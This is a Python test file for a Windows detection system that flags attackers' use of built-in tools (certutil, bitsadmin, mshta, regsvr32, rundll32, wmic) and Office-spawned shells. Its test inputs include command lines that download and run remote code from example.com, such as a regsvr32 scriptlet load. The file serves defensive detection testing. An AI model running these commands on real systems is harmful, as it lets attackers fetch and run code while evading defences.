"""Windows' own tools used by attackers (rules 3.1). No Elasticsearch, no model. Plain runner: python this_file.py"""
import json
import sys
import tempfile
from datetime import datetime, timedelta, timezone
from pathlib import Path
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))
import new_program_job as N  # noqa: E402
import system_tools as T  # noqa: E402
import system_tools_job as J  # noqa: E402

T0 = datetime(2027, 1, 5, 10, 20, tzinfo=timezone.utc)
SYS32 = "C:\\Windows\\System32\\"


def at(minute):
    return (T0 + timedelta(minutes=minute)).isoformat().replace("+00:00", "Z")


def start(tool, cmd, parent="C:\\Windows\\explorer.exe", minute=0, rec=None):
    return {"@timestamp": at(minute), "winlog": {"event_id": "4688", "channel": "Security", "record_id": rec, "event_data": {
        "NewProcessName": SYS32 + tool, "ParentProcessName": parent, "CommandLine": cmd, "SubjectUserName": "anna"}}}


def sysmon(event, minute=0, **d):
    return {"@timestamp": at(minute), "winlog": {"event_id": event, "channel": "Microsoft-Windows-Sysmon/Operational", "event_data": {"User": "PC\\anna", **d}}}


def kinds(ev):
    return [(h.kind, h.risk) for h in T.start_hits(ev, "PC\\anna")]


def test_commands_that_fetch_or_run_foreign_code():
    for tool, cmd, want in (
            ("certutil.exe", "certutil -urlcache -split -f http://example.com/a.txt a.txt", 80), ("certutil.exe", "certutil -decode a.txt a.exe", 50),
            ("certutil.exe", 'certutil.exe -addstore -f "Root" "C:\\Users\\a\\AppData\\Local\\Temp\\x.sst"', None), ("certutil.exe", "certutil -hashfile C:\\a.iso SHA256", None),
            ("bitsadmin.exe", "bitsadmin /transfer job https://example.com/a.exe C:\\a.exe", 80), ("bitsadmin.exe", "bitsadmin /list", None),
            ("mshta.exe", "mshta https://example.com/a.hta", 80), ("mshta.exe", "mshta vbscript:Close(1)", 80), ("mshta.exe", 'mshta "C:\\Users\\a\\Downloads\\a.hta"', 50),
            ("regsvr32.exe", "regsvr32 /s /n /u /i:https://example.com/a.sct scrobj.dll", 80), ("regsvr32.exe", "regsvr32 /s C:\\Windows\\System32\\x.dll", None),
            ("rundll32.exe", "rundll32.exe C:\\Users\\a\\AppData\\Local\\Temp\\a.dll,Start", 50), ("rundll32.exe", "rundll32.exe shell32.dll,Control_RunDLL ncpa.cpl", None),
            ("rundll32.exe", "rundll32.exe C:\\Windows\\system32\\davclnt.dll,DavSetCookie nas http://nas/share", None),
            ("rundll32.exe", "rundll32.exe C:\\Windows\\system32\\davclnt.dll,DavSetCookie x.example.com http://x.example.com/share", 80),
            ("wmic.exe", "wmic process call create notepad.exe", 50), ("wmic.exe", "wmic os get caption", None),
            ("wscript.exe", 'wscript "C:\\Users\\a\\Downloads\\invoice.js"', 50),
            ("cscript.exe", 'cscript //Nologo "C:\\Users\\a\\AppData\\Local\\Programs\\DockerDesktop\\regList.wsf" A', None)):
        assert kinds(start(tool, cmd)) == ([("command", want)] if want else []), cmd


def test_a_text_that_only_mentions_the_command_does_not_count():
    assert kinds(start("bash.exe", 'grep "certutil -urlcache http://example.com" notes.txt')) == []
    assert kinds(start("powershell.exe", "Select-String 'mshta https://example.com' x.txt")) == []


def test_children_of_office_and_browsers():
    word, chrome = "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe"
    assert kinds(start("powershell.exe", "powershell -c Get-Date", word)) == [("child", 80)]
    assert kinds(start("cmd.exe", "cmd /c a.bat", chrome)) == [("child", 55)]
    assert kinds(start("cmd.exe", 'cmd.exe /d /c "helper.exe" chrome-extension://abc/ < \\\\.\\pipe\\x', chrome)) == []
    assert kinds(start("rundll32.exe", "rundll32.exe shell32.dll,OpenAs_RunDLL C:\\a.xyz", chrome)) == []
    assert kinds(start("splwow64.exe", "splwow64.exe 8192", word)) == [] and kinds(start("powershell.exe", "powershell", "C:\\Windows\\explorer.exe")) == []
    assert kinds(start("powershell.exe", "powershell -c sentinel_demo_alert", word)) == [], "the hourly rules already alert on this start"
    assert sorted(kinds(start("mshta.exe", "mshta https://example.com/a", word))) == [("child", 80), ("command", 80)]


def test_sysmon_rules():
    assert kinds(sysmon("1", Image="C:\\Users\\a\\svc.exe", OriginalFileName="PowerShell.EXE")) == [("renamed", 60)]
    assert kinds(sysmon("1", Image=SYS32 + "cmd.exe", OriginalFileName="Cmd.Exe")) == [] and kinds(sysmon("1", Image="C:\\a.exe", OriginalFileName="-")) == []
    net = lambda tool, ip="93.184.216.34", init="true": T.connect_hit(sysmon("3", Image=SYS32 + tool, DestinationIp=ip, DestinationPort="443", Initiated=init), "u")  # noqa: E731
    assert net("mshta.exe").kind == "connect" and net("powershell.exe").kind == "ps_net" and net("svchost.exe") is None
    assert net("mshta.exe", "192.168.1.1") is None and net("mshta.exe", init="false") is None


def test_one_document_per_hour_and_two_kinds_are_high():
    word = "C:\\x\\WINWORD.EXE"
    hits = [h for e in (start("mshta.exe", "mshta https://example.com/a", word), start("certutil.exe", "certutil -decode a b", minute=5),
                        start("certutil.exe", "certutil -decode a b", minute=6), start("certutil.exe", "certutil -decode a b", minute=60)) for h in T.start_hits(e, "PC\\anna")]
    (i, a), (j, b) = T.alerts("analyst", hits)
    assert i == "live-systemtool-PC-anna-2027010510" and j.endswith("11") and a["sentinel"]["risk_score"] == 85 and a["sentinel"]["severity"] == "high"
    assert b["sentinel"]["severity"] == "medium" and any("2 time(s)" in r for r in a["sentinel"]["reasons"]) and a["threat"]["technique"]["id"] == ["T1204.002", "T1218"]
    assert "example.com" not in json.dumps(a), "the command line is not repeated"


def test_test_stage_goes_to_the_file_once():
    hit = T.Hit("PC\\anna", T0, "ps_net", 50.0, "x")
    assert T.split([hit]) == ([], [hit])
    with tempfile.TemporaryDirectory() as t:
        p = Path(t) / "a" / "log.jsonl"
        assert J.log_test([hit, hit], p) == 1 and J.log_test([hit], p) == 0 and len(p.read_text().splitlines()) == 1


def test_the_job_reads_whole_hours_and_an_error_does_not_stop_the_other_rules():
    asked = []

    def fake(es, filters, begin, end, auth, ca, fields=None, index="sentinel-windows-*"):
        asked.append(begin)
        ev = start("certutil.exe", "certutil -decode a b", rec=7)
        return ([{"_source": ev}, {"_source": ev}] if index == "sentinel-windows-*" else []), True

    now = T0 + timedelta(minutes=45)  # 11:05, the last run was at 10:58
    with mock.patch.object(J.pipe, "fetch_all_events", fake):
        alerts, test, out = J.run(now, "PC", (now - timedelta(minutes=7)).isoformat(), None, None)
        assert out == {"system_tools": {"command": 1}, "test_stage": {}, "system_tools_sysmon": True}, out
        assert set(asked) == {"2027-01-05T10:00:00+00:00"} and len(alerts) == 1 and alerts[0][1]["user"]["name"] == "PC\\anna"
    with mock.patch.object(N.tools_job, "run", side_effect=ValueError):
        state = {"tools_since": "x"}
        assert N.system_tools(now, "PC", state, None, None, False) == ([], {"system_tools_error": "ValueError"}) and state["tools_since"] == "x"


if __name__ == "__main__":
    for name, fn in list(globals().items()):
        if name.startswith("test_"):
            fn()
            print("PASS", name)
